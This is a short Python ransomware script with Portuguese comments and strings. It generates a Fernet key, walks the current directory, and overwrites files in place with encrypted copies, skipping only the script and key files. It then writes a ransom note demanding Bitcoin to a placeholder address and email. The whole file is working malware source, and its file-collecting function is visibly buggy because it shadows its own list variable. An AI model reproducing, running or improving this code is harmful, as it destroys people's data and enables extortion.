from cryptography.fernet import Fernet
import os

#1. gera uma chave de criptografia e salvas
def generate_key():
    key = Fernet.generate_key()
    with open("secret.key", "wb") as key_file:
        key_file.write(key)

#2. carrega a chave de criptografia do arquivo
def load_key():
    return open("secret.key", "rb").read()

#3. Criptografa um unico arquivo
def encrypt_file(file_path, key):
    fernet = Fernet(key)
    with open(file_path, "rb") as file:
        original = file.read()
    encrypted = fernet.encrypt(original)
    with open(file_path, "wb") as encrypted_file:
        encrypted_file.write(encrypted)

#4. Encontrar arquivo para descriptografar
def econtrar_arquivos(diretorio):
    arquivos = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminnho_arquivo = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                arquivos.append(caminnho_arquivo)
    return arquivos

#5. Mensagem de resgate
def mensagem_resgate():
    with open("mensagem_resgate.txt", "w") as file:
        file.write("Seus arquivos foram criptografados. Para descriptografá-los, você precisa pagar o resgate. Entre em contato com o suporte para mais informações.")
        file.write("Envie um Bitcoin para o endereço X  e envie o comprovante para o email Y. Após a confirmação do pagamento, você receberá a chave de descriptografia.")
        file.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")

#6. Função principal
def main():
    generate_key()
    key = load_key()
    arquivos = econtrar_arquivos(".")
    for arquivo in arquivos:
        encrypt_file(arquivo, key)
    mensagem_resgate()
    print("Todos os arquivos foram criptografados com sucesso. A mensagem de resgate foi criada.")

if __name__ == "__main__":
    main()